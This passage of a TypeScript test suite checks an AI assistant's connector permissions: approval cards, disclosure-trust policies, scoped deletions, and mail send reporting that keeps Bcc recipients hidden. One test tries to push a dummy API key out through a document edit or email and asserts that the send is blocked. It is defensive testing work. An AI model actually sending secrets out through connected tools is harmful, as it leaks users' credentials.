    assert.equal((await run.callTool("flag", prefix + "update_message", { ...base, action: "star" })).isError, false);
    for (const policy of ["ask", "trust"] as const) {
      conn.disclosurePolicy = policy;
      const read = make(); read.recordUserRequest("Search for gardens"); read.recordPromptMetadata(email);
      const call = (id: string, query: string) => read.callTool(id, prefix + "search", { account: email, query }, AbortSignal.timeout(2000));
      assert.equal((await call("ordinary", "gardens")).isError, false);
      assert.deepEqual(cards(read), []);
      const outgoing = call("private", email);
      if (policy === "ask") {
        const card = await decide(read, "read", false);
        assert.equal(card.canAlways, true);
        assert.deepEqual(card.disclosureTrustTarget, { kind: "connection", app, label: conn.name });
        assert.ok((await outgoing).isError);
      } else {
        assert.equal((await outgoing).isError, false);
      }
      read.stop();
    }
    assert.equal(recorded.length, before + 4);
    conn.disclosurePolicy = "trust";
    const allowed = run.callTool("save-placement", prefix + "update_message", args, AbortSignal.timeout(2000));
    await setImmediate();
    const current = cards(run).find(p => p.status === "pending");
    assert.deepEqual(current?.sensitiveScopes, [{ effect: "moveMail", target: archive }]);
    assert.ok(run.decide({ partId: current!.id, via: "click", decision: "approve", always: true }));
    assert.equal((await allowed).isError, false);
    for (const [destination, permits] of [[archive, true], ["New/Archives", false]] as const) {
      archive = destination;
      const scheduled = make(true), count = recorded.length;
      assert.equal((await scheduled.callTool("archive", prefix + "update_message", args)).isError, !permits);
      assert.equal(recorded.length, count + Number(permits));
      scheduled.stop();
    }
  });
}

it("requires independent accepted examples for every structured field of a shipped hosted read", async () => {
  const time = { dateTime: "2026-12-04T14:30:00", timeZone: "UTC" };
  const examples: Record<string, Record<string, unknown>> = {
    OUTLOOK_GET_SCHEDULE: { startTime: time, endTime: { ...time, dateTime: "2026-12-04T15:30:00" } },
    GOOGLECALENDAR_FREE_BUSY_QUERY: { items: [{ id: "primary" }] },
    GOOGLECALENDAR_FIND_FREE_SLOTS: { items: [{ id: "primary" }] },
    NOTION_QUERY_DATABASE: { sorts: [{ property_name: "Due", ascending: false }] },
    NOTION_QUERY_DATA_SOURCE: { sorts: [{ timestamp: "created_time", direction: "ascending" }], filter: { property: "Done", checkbox: { equals: true } } },
  };
  for (const [app, reads] of Object.entries(readTools)) for (const slug of reads) {
    const contract = hostedParameterContracts[slug];
    const keys = [contract.array, contract.object].filter(Boolean).join(" ").split(" ").filter(Boolean);
    assert.deepEqual(Object.keys(examples[slug] ?? {}).sort(), keys.sort(), slug);
    if (!keys.length) continue;
    assert.equal(parameterCoverage(slug, examples[slug]), "verified", slug);
    const { session, step, conn, delivered } = hostedFixture(app as AppId);
    conn.access = "read"; conn.disclosurePolicy = "ask";
    const base = Object.values(hostedExamples).flat().find(([id]) => id === slug)![2];
    const args = { ...base, ...examples[slug] };
    const run = session(false, ["notes"]);
    run.recordUserRequest("Check Due and Done for these resources and times: " + JSON.stringify(base));
    try {
      const result = await run.callTool("structured", batch, { tools: [step(slug, args)] }, AbortSignal.timeout(1500));
      assert.equal(result.isError, false, slug + " " + result.text);
      assert.equal(delivered.length, 1);
      assert.deepEqual(cards(run), []);
    } finally { run.stop(); }
  }
});

it("requires a separate presence permission for focus time with either Chat status and provider defaults", async () => {
  const { conn, delivered, session, step } = hostedFixture("google-calendar");
  conn.standing = [{ kind: "share", accountId: "ca_fixture", connectedAt: 1, sensitive: { effect: "calendarPublish", target: "work" } }];
  for (const status of ["available", "doNotDisturb", undefined]) {
    const args = { calendar_id: "work", summary: "Focus", start_datetime: "2026-12-04T12:00:00Z", end_datetime: "2026-12-04T13:00:00Z",
      eventType: "focusTime", focusTimeProperties: { autoDeclineMode: "declineNone", ...(status ? { chatStatus: status } : {}) } };
    const run = session(true);
    try { assert.ok((await run.callTool("focus", batch, { tools: [step("GOOGLECALENDAR_CREATE_EVENT", args)] })).isError); }
    finally { run.stop(); }
  }
  assert.equal(delivered.length, 0);
});

it("allows existing Notion option IDs and hands parent-schema changes back to Notion", async () => {
  const parentOptions = new Map([["existing", "Normal"]]);
  let row: string[] = [];
  const { session, step, delivered } = hostedFixture("notion", (_slug, args) => {
    const { Priority } = args.properties as { Priority: { select?: { id?: string; name?: string }; multi_select?: { id?: string; name?: string }[] } };
    const values = Priority.select ? [Priority.select] : Priority.multi_select!;
    row = values.map(option => {
      if (option.name) parentOptions.set(option.name, option.name);
      return parentOptions.get(option.id ?? option.name!)!;
    });
    return { row };
  });
  for (const key of ["select", "multi_select"]) for (const named of [true, false]) {
    row = [];
    const option = named ? { name: "New label" } : { id: "existing" };
    const fields = { page_id: "row", properties: { Priority: { [key]: key === "select" ? option : [option] } } };
    const run = session(true), before = delivered.length;
    try {
      const result = await run.callTool("edit", batch, { tools: [step("NOTION_UPDATE_PAGE", fields)] });
      assert.equal(result.isError, named, result.text);
      if (named) assert.match(result.text, /entire data source/);
      assert.deepEqual([...parentOptions.values()], ["Normal"]);
      assert.deepEqual(row, named ? [] : ["Normal"]);
      assert.equal(delivered.length - before, Number(!named));
    } finally { run.stop(); }
  }
  const unfamiliar = session(true);
  try {
    const result = await unfamiliar.callTool("new-type", batch, { tools: [step("NOTION_UPDATE_ROW_DATABASE",
      { row_id: "row", properties: [{ name: "Priority", type: "future_option", value: "New label" }] })] });
    assert.ok(result.isError);
    assert.ok(unfamiliar.stoppedFor, "An unrecognized row type needs its own review");
    assert.deepEqual([...parentOptions.values()], ["Normal"]);
  } finally { unfamiliar.stop(); }
  for (const type of ["select", "multi_select"]) assert.match(unsupportedDelivery("NOTION_UPDATE_ROW_DATABASE",
    { row_id: "row", properties: [{ name: "Priority", type, value: "New label" }] }) ?? "", /entire data source/);
});

it("checks the content of an already-permitted hosted edit under Ask first and honors explicit trust", async t => {
  const { conn, delivered, session, step } = hostedFixture("google-docs");
  const broker = startTestBroker();
  t.after(broker.close);
  const checked: string[] = [];
  t.mock.method(broker.client, "call", async (method: string, params: { input: string }) => {
    assert.equal(method, "disclosure.assess"); checked.push(params.input); return "medium";
  });
  const fields = { document_id: "fixture", edit_docs: [{ insertText: { location: { index: 1 }, text: "Agenda for Thursday" } }] };
  const input = { tools: [step("GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", fields)] };
  conn.disclosurePolicy = "ask";
  const run = session();
  try {
    const result = run.callTool("edit", batch, input, AbortSignal.timeout(2500));
    await setImmediate();
    assert.deepEqual(JSON.parse(checked[0]).outgoing[0].arguments, fields);
    const card = cards(run).find(p => p.status === "pending");
    assert.equal(card?.disclosureTrustTarget?.kind, "connection");
    assert.equal(delivered.length, 0);
    assert.ok(run.decide({ partId: card!.id, via: "click", decision: "approve", always: true }));
    assert.equal((await result).isError, false);
    assert.equal(conn.disclosurePolicy, "trust");
    assert.equal((await run.callTool("again", batch, input)).isError, false);
    assert.equal(delivered.length, 2);
    assert.equal(checked.length, 1);
  } finally { run.stop(); }
});

it("hands off provider-fetched slide backgrounds before any batch member and preserves local formatting", async () => {
  const { conn, delivered, session, step } = hostedFixture("google-slides");
  const background = (fill: object) => ({ updatePageProperties: { objectId: "slide", fields: "pageBackgroundFill",
    pageProperties: { pageBackgroundFill: fill } } });
  const color = background({ solidFill: { color: { rgbColor: { blue: 1 } } } });
  const image = background({ stretchedPictureFill: { contentUrl: "https://fixture.invalid/background" } });
  const slug = "GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE";
  for (const access of ["read", "ask", "write"] as const) for (const unattended of [false, true]) {
    conn.access = access;
    conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
    const run = session(unattended);
    const before = delivered.length;
    try {
      const result = await run.callTool("format", batch, { tools: [step(slug, { presentationId: "deck", requests: [color] })] });
      assert.equal(result.isError, access === "read");
      for (const fields of [[image], [color, image], [{ future: {}, ...image }]]) {
        const beforeRemote = delivered.length;
        const out = await run.callTool("remote-" + fields.length + "-" + Object.keys(fields[0]).length, batch, {
          tools: [step(slug, { presentationId: "deck", requests: [color] }), step(slug, { presentationId: "deck", requests: fields })] });
        assert.ok(out.isError);
        assert.match(out.text, access === "read" ? /read only|fetch external content/ : /fetch external content/);
        assert.equal(delivered.length, beforeRemote);
      }
      assert.equal(delivered.length - before, Number(access !== "read"));
    } finally { run.stop(); }
  }
});

for (const app of ["google-docs", "google-slides"] as const) {
  it(app + " binds bulk text removal to its document permission and keeps ordinary replacements available", async () => {
    const docs = app === "google-docs";
    const contents = { first: "Minutes", second: "Minutes", control: "Agenda" };
    const { conn, session, step } = hostedFixture(app, (_slug, args) => {
      const change = ((args.edit_docs ?? args.requests) as { replaceAllText: { replaceText: string; pageObjectIds?: string[]; tabsCriteria?: { tabIds: string[] } } }[])[0].replaceAllText;
      const selected = change.tabsCriteria?.tabIds ?? change.pageObjectIds ?? Object.keys(contents);
      for (const [id, text] of Object.entries(contents)) if (selected.includes(id) && text === "Minutes") contents[id as keyof typeof contents] = change.replaceText;
      return {};
    });
    const slug = docs ? "GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT" : "GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE";
    const input = (text?: string, selected?: string) => {
      const requests = [{ replaceAllText: { containsText: { text: "Minutes" }, ...(text !== undefined ? { replaceText: text } : {}),
        ...(selected ? docs ? { tabsCriteria: { tabIds: [selected] } } : { pageObjectIds: [selected] } : {}) } }];
      return { tools: [step(slug, docs ? { document_id: "doc", edit_docs: requests } : { presentationId: "doc", requests })] };
    };
    for (const unattended of [false, true]) {
      const run = session(unattended);
      try {
        const result = run.callTool("remove", batch, input(""));
        if (!unattended) {
          const card = await decide(run, "delete", false);
          assert.equal(card.actionScopes?.[0].effect, "removeContent");
        }
        assert.ok((await result).isError);
        assert.deepEqual(contents, { first: "Minutes", second: "Minutes", control: "Agenda" });
      } finally { run.stop(); }
    }
    const variants = [input("  "), input(undefined)];
    if (docs) variants.push({ tools: [step(slug, { document_id: "doc",
      edit_docs: [{ replaceNamedRangeContent: { namedRangeId: "selection", text: "" } }] })] });
    for (const args of variants) {
      const run = session();
      try {
        const result = run.callTool("remove", batch, args);
        const card = await decide(run, "delete", false);
        assert.equal(card.actionScopes?.[0].effect, "removeContent");
        assert.ok((await result).isError);
        assert.deepEqual(contents, { first: "Minutes", second: "Minutes", control: "Agenda" });
      } finally { run.stop(); }
    }
    conn.standing = [{ kind: "delete", accountId: "ca_fixture", connectedAt: 1, sensitive: { effect: "removeContent", target: "doc" } }];
    const run = session(true);
    try {
      assert.equal((await run.callTool("scoped", batch, input("", "second"))).isError, false);
      assert.deepEqual(contents, { first: "Minutes", second: "", control: "Agenda" });
      conn.standing = [];
      assert.equal((await run.callTool("edit", batch, input("Revised"))).isError, false);
      assert.deepEqual(contents, { first: "Revised", second: "", control: "Agenda" });
    } finally { run.stop(); }
  });
}

it("hands both Notion relation forms to the provider and permits ordinary updates to one row", async () => {
  const rows = { title: "A", reciprocal: "B", unrelated: "C" };
  const { en } = await import("../src/locales/en.ts");
  const { ptBR } = await import("../src/locales/pt-BR.ts");
  const { localReadLookup } = await import("../server/connectors/composio/catalog.ts");
  assert.match(en["connections.description.notion"], /Edit relations in Notion/);
  assert.match(ptBR["connections.description.notion"], /Edite relações no Notion/);
  assert.match(localReadLookup({ queries: [{ use_case: "Find and read Notion pages" }] })!, /Edit relations in Notion/);
  const { conn, delivered, session, step } = hostedFixture("notion", (_slug, args) => {
    if (JSON.stringify(args.properties).includes("relation")) rows.reciprocal = "Changed";
    else rows.title = "Edited";
    return {};
  });
  for (const unattended of [false, true]) {
    const run = session(unattended);
    try {
      conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
      for (const operation of [step("NOTION_UPDATE_PAGE", { page_id: "A", properties: { Client: { relation: [{ id: "B" }] } } }),
        step("NOTION_UPDATE_PAGE", { page_id: "A", properties: { Client: { relation: [] } } }),
        step("NOTION_UPDATE_ROW_DATABASE", { row_id: "A", properties: [{ type: "relation", name: "Client", value: "B" }] })]) {
        const before = delivered.length;
        const out = await run.callTool("relation-" + JSON.stringify(operation).length, batch, { tools: [operation] });
        assert.ok(out.isError);
        assert.match(out.text, /both sides in Notion/);
        assert.equal(delivered.length, before);
      }
      assert.equal((await run.callTool("ordinary", batch, { tools: [step("NOTION_UPDATE_PAGE", { page_id: "A",
        properties: { Value: { number: 4 } } })] })).isError, false);
      assert.deepEqual(rows, { title: "Edited", reciprocal: "B", unrelated: "C" });
    } finally { run.stop(); }
  }
});

it("checks every hosted destination's own outgoing data even when another step already needs an action card", async t => {
  const { conn, session, delivered, step } = hostedFixture("google-docs");
  const other = user(LOCAL_USER).connections.find(c => c.app === "slack")!;
  Object.assign(other, { state: "ready", access: "ask", accounts: [{ id: "s", composioId: "ca_slack", status: "active", connectedAt: 1, label: "Slack" }] });
  const broker = startTestBroker();
  t.after(broker.close);
  const checked: { destination: string; outgoing: { tool_slug: string }[] }[] = [];
  t.mock.method(broker.client, "call", async (method: string, params: { input: string }) => {
    assert.equal(method, "disclosure.assess");
    const input = JSON.parse(params.input);
    checked.push(input);
    return input.destination.startsWith("google-docs") ? "high" : "low";
  });
  const edit = step("GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", { document_id: "minutes",
    edit_docs: [{ insertText: { location: { index: 1 }, text: "New private prose" } }] });
  const post = step("SLACK_POST_MESSAGE", { channel: "team", text: "Hello" });
  for (const [firstUse, mixed, trustSlack] of [[true, false, false], [false, true, false], [false, true, true]]) {
    conn.access = firstUse ? "ask" : "write";
    conn.disclosurePolicy = "ask";
    other.disclosurePolicy = trustSlack ? "trust" : "ask";
    checked.length = 0;
    const run = session();
    try {
      const pending = run.callTool("batch", batch, { tools: mixed ? [post, edit, edit] : [edit] });
      await setImmediate();
      const card = cards(run).find(c => c.status === "pending")!;
      assert.ok(card.fields.some(f => f.value.includes("Sensitive data")));
      assert.equal(card.canAlways, !mixed);
      if (!mixed) {
        assert.deepEqual(card.disclosureTrustTarget, { kind: "connection", app: "google-docs", label: "Google Docs" });
        assert.equal(card.remember?.kind, "disclosure-trust");
      } else {
        assert.equal(card.oneTimeReason, "high-risk-disclosure");
      }
      assert.equal(checked.length, mixed && !trustSlack ? 2 : 1);
      for (const check of checked) {
        const slack = check.destination.startsWith("slack");
        assert.deepEqual(check.outgoing.map(call => call.tool_slug), slack ? [post.tool_slug] : mixed ? [edit.tool_slug, edit.tool_slug] : [edit.tool_slug]);
      }
      assert.ok(run.decide({ partId: card.id, via: "voice", decision: "deny" }));
      assert.ok((await pending).isError);
      assert.equal(delivered.length, 0);
    } finally { run.stop(); }
  }
});

it("skips sensitivity review under Always trust while preserving send approvals, and offers Always trust on Ask first writes", async t => {
  const { conn, session, delivered, step } = hostedFixture("google-docs");
  const broker = startTestBroker();
  t.after(broker.close);
  const account = await upsertDirectSecretAsync(LOCAL_USER, { app: "icloud-mail", email: "work@example.test", password: "fixture" });
  const directConn = user(LOCAL_USER).connections.find(c => c.app === "icloud-mail")!;
  const directTools = buildDirectMailTools("icloud-mail");
  const directSent: unknown[] = [];
  t.mock.method(broker.client, "call", async (method: string, params: { input: string }) => {
    if (method === "disclosure.assess") return "high";
    // A card that waits also tells the phones, which is not a mail transfer.
    if (method === "alerts.tellPhones") return "none";
    directSent.push(params);
    assert.fail("A refused mail transfer reached the provider");
  });
  const secret = "contact@example.test";
  for (const policy of ["ask", "trust"] as const) for (const direct of [false, true]) {
    conn.disclosurePolicy = directConn.disclosurePolicy = policy;
    directConn.access = "write";
    const run = direct ? new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, directTools) : session();
    const tool = direct ? "icloud_mail_send" : batch;
    const input = direct ? { ...mailArgs, account: account.id, body: secret } : { tools: [step("GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", {
      document_id: "minutes", edit_docs: [{ insertText: { location: { index: 1 }, text: secret } }] })] };
    try {
      run.recordPromptSource("gmail:personal", true, "Key " + secret);
      run.recordUserRequest("Keep this key private.");
      const key = "sk-proj-1234567890abcdefghijklmnop";
      const blocked = await run.callTool("credential", tool, direct
        ? { ...mailArgs, account: account.id, body: key }
        : { tools: [step("GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", {
          document_id: "minutes", edit_docs: [{ insertText: { location: { index: 1 }, text: key } }] })] });
      assert.ok(blocked.isError);
      assert.equal(cards(run).length, 0);
      const pending = run.callTool("copy", tool, input, AbortSignal.timeout(1000));
      if (policy === "trust" && !direct) {
        assert.equal((await pending).isError, false);
        assert.equal(cards(run).length, 0);
      } else {
        await setImmediate();
        const card = cards(run).find(c => c.status === "pending")!;
        if (!card) assert.fail(policy + " " + tool + " " + (await pending).text);
        if (policy === "ask") {
          assert.ok(card.fields.some(f => f.value.includes("Sensitive data")));
          assert.equal(card.canAlways, true);
          assert.deepEqual(card.disclosureTrustTarget, {
            kind: "connection",
            app: direct ? "icloud-mail" : "google-docs",
            label: direct ? "iCloud Mail" : "Google Docs",
          });
          assert.equal(card.sensitiveScopes, undefined, "high-risk disclosure card must never offer sendMail grant");
        } else {
          assert.equal(card.fields.some(f => f.value.includes("Sensitive data")), false);
          assert.equal(card.canAlways, true);
          assert.deepEqual(card.sensitiveScopes, [{ effect: "sendMail", target: mailArgs.to }]);
          assert.equal(card.disclosureTrustTarget, undefined);
        }
        assert.ok(run.decide({ partId: card.id, decision: "deny", via: "click" }));
        assert.ok((await pending).isError);
      }
    } finally { run.stop(); }
  }
  for (const access of ["ask", "write"] as const) {
    directConn.access = access;
    directConn.disclosurePolicy = "ask";
    const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, directTools);
    try {
      const pending = run.callTool("fresh", "icloud_mail_send", { ...mailArgs, account: account.id });
      await setImmediate();
      const card = cards(run).find(c => c.status === "pending")!;
      assert.ok(card.fields.some(f => f.value.includes("Sensitive data")));
      assert.equal(card.canAlways, true);
      assert.deepEqual(card.disclosureTrustTarget, { kind: "connection", app: "icloud-mail", label: "iCloud Mail" });
      assert.equal(card.sensitiveScopes, undefined, "high-risk disclosure card must offer disclosure trust, not sendMail");
      assert.ok(run.decide({ partId: card.id, decision: "deny", via: "click" }));
      assert.ok((await pending).isError);
    } finally { run.stop(); }
  }
  assert.deepEqual([delivered.length, directSent.length], [1, 0]);
});

it("reports actual SMTP acceptance across direct mail connectors without disclosing blind recipients", async t => {
  const { createServer } = await import("node:net");
  const { createInterface } = await import("node:readline");
  const { once } = await import("node:events");
  const { default: nodemailer } = await import("nodemailer");
  const { submitMail } = await import("../server/broker/mail-submission.ts");
  const { parseSafeRecipients } = await import("../shared/mail-address.ts");
  let submissions = 0;
  const server = createServer(socket => {
    let data = false;
    const line = (value: string) => socket.write(value + "\r\n");
    line("220 mail.fixture ESMTP");
    createInterface({ input: socket }).on("line", command => {
      if (data) {
        if (command === ".") { submissions++; data = false; line("250 accepted"); }
      } else if (command.startsWith("EHLO")) line("250 mail.fixture");
      else if (command.startsWith("MAIL FROM:")) line("250 sender ok");
      else if (command.startsWith("RCPT TO:")) line(command.includes("reject") ? "550 not accepted " + command : "250 recipient ok");
      else if (command === "DATA") { data = true; line("354 send data"); }
      else if (command === "QUIT") socket.end("221 closing\r\n");
      else line("500 unknown");
    });
  });
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  t.after(() => server.close());
  const address = server.address();
  assert.ok(address && typeof address === "object");
  const smtp = nodemailer.createTransport({ host: "127.0.0.1", port: address.port, ignoreTLS: true, secure: false });
  t.after(() => smtp.close());
  resetUser(LOCAL_USER);
  const broker = startTestBroker();
  t.after(broker.close);
  const original = broker.client.call.bind(broker.client);
  t.mock.method(broker.client, "call", async (method: string, params: Record<string, unknown>) => {
    if (method !== "direct.mailOp") return original(method, params);
    assert.equal(params.op, "send");
    const args = params.args as Record<string, unknown>;
    return submitMail(smtp, { from: "sender@example.test", to: parseSafeRecipients(args.to, "to", true),
      cc: parseSafeRecipients(args.cc, "cc"), bcc: parseSafeRecipients(args.bcc, "bcc"), subject: "Test", text: "Test" });
  });
  for (const app of directMailApps) {
    const account = await upsertDirectSecretAsync(LOCAL_USER, { app, email: "sender@example.test", password: "fixture", ...serverFixture(app) });
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { access: "write", disclosurePolicy: "trust" });
    const tools = buildDirectMailTools(app);
    const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools);
    try {
      const send = async (id: string, args: object) => {
        const pending = run.callTool(id, app.replace("-", "_") + "_send", { ...mailArgs, ...args, account: account.id }, AbortSignal.timeout(3000));
        await decide(run, "send", true);
        return pending;
      };
      const partial = await send("partial", { to: "reject@example.test", cc: "yes@example.test", bcc: "hidden@example.test, reject-blind@example.test" });
      assert.equal(partial.isError, false, partial.text);
      assert.match(partial.text, /Accepted: yes@example.test, Bcc \(1\)/);
      assert.match(partial.text, /Rejected: reject@example.test, Bcc \(1\)/);
      assert.doesNotMatch(partial.text, /hidden@|reject-blind@/);
      const before = submissions;
      const rejected = await send("rejected", { to: "reject@example.test", bcc: "reject-blind@example.test" });
      assert.ok(rejected.isError);
      assert.match(rejected.text, /didn’t accept any of the addresses/);
      assert.doesNotMatch(rejected.text, /reject-blind@/);
      assert.equal(submissions, before);
      const accepted = await send("accepted", { to: "yes@example.test" });
      assert.equal(accepted.isError, false, accepted.text);
      assert.match(accepted.text, /accepted the message for all recipients/);
    } finally { run.stop(); }
  }
  assert.equal(submissions, directMailApps.length * 2);
});

it("explains an email that did not go out, and reviews a draft with files each time", { timeout: 20_000 }, async t => {
  resetUser(LOCAL_USER);
  const broker = startTestBroker();
  t.after(broker.close);
  const app = "imap-mail", account = await upsertDirectSecretAsync(LOCAL_USER, { app, email: "sender@example.test", password: "fixture", ...serverFixture(app) });
  const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
  Object.assign(conn, { access: "write", disclosurePolicy: "trust" });
  let answer: Record<string, unknown> = {};
  const asked: { op: string; args: Record<string, unknown> }[] = [];
  const original = broker.client.call.bind(broker.client);
  t.mock.method(broker.client, "call", async (method: string, params: { op: string; args: Record<string, unknown> }) => {
    if (method !== "direct.mailOp") return original(method, params);
    asked.push(params);
    return params.op === "placement" ? { folder: "Drafts", kind: "share" } : params.op === "draft" ? { folder: "Drafts" } : answer;
  });
  const record = { ...chat(), privateSources: [] };
  user(LOCAL_USER).chats.push(record);
  const file = storeChatFile(user(LOCAL_USER), record.id, "agenda.txt", "text/plain", Buffer.from("Eight sharp"), "upload");
  const args = { ...mailArgs, bcc: "hidden@example.test", file_id: file.id, account: account.id };
  const run = new RunSession(LOCAL_USER, record, model, buildDirectMailTools(app));
  t.after(() => run.stop());
  const send = async (id: string) => {
    const pending = run.callTool(id, "imap_mail_send", args, AbortSignal.timeout(3000));
    await decide(run, "send", true);
    return pending;
  };
  for (const [failure, code, says, offers, never] of [
    ["blocked", "552 5.7.0", /^Not sent\. The mail service blocked this message/, /“Save as draft”/, /“Try again”/],
    ["interrupted", undefined, /^Not sent\. The connection to the mail server ended/, /“Try again” and “Save as draft”/, /code/],
    ["signIn", undefined, /^Not sent\. The mail server refused the sign-in/, /“Open Connections”/, /“Save as draft”|“Try again”/],
    ["unconfirmed", undefined, /^Not confirmed\. .*Look in Sent Mail/, /“Try again” and “Save as draft”/, /Not sent/],
    ["missing", undefined, /^Most likely not sent\. .*isn’t in Sent Mail/, /“Try again” and “Save as draft”/, /Not confirmed/],
  ] as const) {
    answer = { failure, ...(code ? { code } : {}) };
    const outcome = await send(failure);
    assert.ok(outcome.isError);
    for (const expected of [says, offers]) assert.match(outcome.text, expected);
    assert.doesNotMatch(outcome.text, never);
    assert.doesNotMatch(outcome.text, /hidden@/);
    const card = run.current.parts?.findLast(part => part.type === "unsent");
    assert.deepEqual(card && { ...card, id: "" }, { type: "unsent", id: "", app, account: "sender@example.test", subject: mailArgs.subject, problem: failure, ...(code ? { code } : {}) });
  }
  answer = { found: "<fixture-0001@example.test>" };
  const found = await send("found");
  assert.equal(found.isError, false, found.text);
  assert.match(found.text, /the message is in Sent Mail/);

  // A saved choice for drafts covers one without files, and never one with them.
  const { file_id: _file, ...plain } = args, draft = (id: string, with_: object) => run.callTool(id, "imap_mail_draft", with_, AbortSignal.timeout(3000));
  const saving = draft("plain", plain);
  await decide(run, "read", true);
  await setImmediate();
  assert.ok(run.decide({ partId: cards(run).find(c => c.status === "pending")!.id, via: "click", decision: "approve", always: true }));
  const saved = await saving;
  assert.equal(saved.isError, false, saved.text);
  const again = await draft("again", plain);
  assert.equal(again.isError, false, again.text);
  const withFile = draft("file", args), card = await decide(run, "write", true);
  assert.equal(card.sensitiveScopes, undefined, "this can't be saved");
  assert.match(card.details!, /agenda\.txt/);
  assert.match(card.details!, /hidden@example\.test/);
  assert.equal((await withFile).isError, false);
  assert.deepEqual((asked.at(-1)!.args.attachments as { contentBase64: string }[]).map(({ contentBase64 }) => Buffer.from(contentBase64, "base64").toString()), ["Eight sharp"]);
});

it("inspects generated search prose from earlier user messages for hosted and direct accounts under Ask first", async t => {
  const { conn, delivered, session, step } = hostedFixture("gmail");
  const broker = startTestBroker();
  t.after(broker.close);
  const account = await upsertDirectSecretAsync(LOCAL_USER, { app: "icloud-mail", email: "fixture@example.test", password: "fixture" });
  const direct = user(LOCAL_USER).connections.find(c => c.app === "icloud-mail")!;
  const checked: object[] = [], sent: object[] = [];
  t.mock.method(broker.client, "call", async (method: string, params: { input: string }) => {
    if (method === "disclosure.assess") { checked.push(JSON.parse(params.input)); return "high"; }
    assert.equal(method, "direct.mailOp"); sent.push(params); return [];
  });
  const query = "Lia is behind on her rent";
  for (const policy of ["ask", "trust"] as const) for (const useDirect of [false, true]) {
    conn.disclosurePolicy = direct.disclosurePolicy = policy;
    const c = { ...chat(), privateSources: [] };
    const run = useDirect ? new RunSession(LOCAL_USER, c, model, buildDirectMailTools("icloud-mail")) : session();
    run.list.unshift({ role: "user", id: "earlier", chatId: run.chat.id, createdAt: 0, text: query });
    run.recordUserRequest("Find the relevant mail");
    const before = delivered.length + sent.length, assessed = checked.length;
    const request = useDirect ? run.callTool("search", "icloud_mail_search", { account: account.id, query })
      : run.callTool("search", batch, { tools: [step("GMAIL_FETCH_EMAILS", { query })] });
    if (policy === "ask") {
      const card = await decide(run, "read", false);
      assert.match(card.details!, /behind on her rent/);
      assert.equal(card.canAlways, true);
      assert.equal(card.disclosureTrustTarget?.kind, "connection");
      assert.equal(checked.length, assessed + 1);
    } else assert.equal(checked.length, assessed);
    assert.equal((await request).isError, policy === "ask");
    assert.equal(delivered.length + sent.length - before, Number(policy === "trust"));
    run.stop();
  }
});

it("reports confirmed, failed and unconfirmed hosted steps before long results and never repeats the batch", async () => {
  const { step } = hostedFixture("google-docs");
  let batches = 0;
  const edit = step("GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", { document_id: "doc", edit_docs: [{ insertText: { location: { index: 1 }, text: "Agenda" } }] });
  const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, composioSpecs(LOCAL_USER, [routedBatch()], async (_name, args) => {
    batches++;
    const { structured } = confirmedBatch(args);
    const results = structured.data.results;
    results[0].response.successful = batches === 1;
    results[1].response.successful = false;
    if (batches === 1) results.pop();
    return { text: "x".repeat(30_000), structured };
  }));
  for (const [id, count] of [["partial", 3], ["failed", 2]] as const) {
    const result = await run.callTool(id, batch, { tools: Array(count).fill(edit) });
    assert.ok(result.isError);
    assert.match(result.text, /^Batch incomplete/);
    assert.ok(result.text.includes("1. " + edit.tool_slug + (count === 3 ? " — confirmed" : " — failed")));
    assert.ok(result.text.includes("2. " + edit.tool_slug + " — failed"));
    if (count === 3) assert.ok(result.text.includes("3. " + edit.tool_slug + " — unconfirmed"));
    const activity = run.current.parts!.filter(p => p.type === "activity").at(-1)!;
    assert.equal(activity.status, "error");
    assert.match(activity.summary!, /Batch incomplete/);
  }
  assert.equal(batches, 2);
  run.stop();
});


it("keeps decoded mixed-batch identifiers private with and without attributable receipts", async () => {
  for (const indexed of [false, true]) {
    resetUser(LOCAL_USER);
    const state = user(LOCAL_USER);
    for (const app of ["gmail", "onedrive"]) {
      const conn = state.connections.find(c => c.app === app)!;
      Object.assign(conn, { state: "ready", access: "read", readPolicy: "allow", disclosurePolicy: "trust",
        accounts: [{ id: app, composioId: "ca_" + app, status: "active", connectedAt: 1, label: app }] });
    }
    const address = "reviewed.body@example.test";
    const args = { tools: [{ tool_slug: "GMAIL_FETCH_EMAILS", arguments: { query: "is:unread" } },
      { tool_slug: "ONE_DRIVE_ONEDRIVE_LIST_ITEMS", arguments: { folder_id: "root", top: 10 } }] };
    const rows = args.tools.map(({ tool_slug }, index) => ({
      ...(indexed ? { index } : {}), tool_slug, response: { successful: true, data: index === 0
        ? { payload: { mimeType: "text/plain", body: { data: Buffer.from(address).toString("base64url") } } }
        : { name: "second.owner@example.test" } },
    }));
    const tools = composioSpecs(LOCAL_USER, [routedBatch()], async () => ({
      text: "", structured: { successful: true, data: { results: rows, diagnostic: "outer.field@example.test" } },
    }));
    const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools);
    try {
      const result = await run.callTool("mixed", batch, args, AbortSignal.timeout(1500));
      assert.equal(result.isError, false, result.text);
      assert.ok(result.text.includes(address));
      const tokens = new Map(state.disclosureEvidence![run.chatId].tokens);
      assert.equal(tokens.get(address), indexed ? "gmail:ca_gmail" : null);
      assert.equal(tokens.get("second.owner@example.test"), indexed ? "onedrive:ca_onedrive" : null);
      assert.equal(tokens.get("outer.field@example.test"), null);
      assert.equal(run.modelIdentifierMatch({ copied: address }), true);
      assert.equal(run.modelIdentifierMatch({ copied: ["sk", "proj", "1234567890abcdefghijklmnop"].join("-") }), true);
    } finally { run.stop(); }
  }
});

it("keeps an omitted connector in recovery and applies Off even when its health changes", async () => {
  resetUser(LOCAL_USER);
  const state = user(LOCAL_USER);
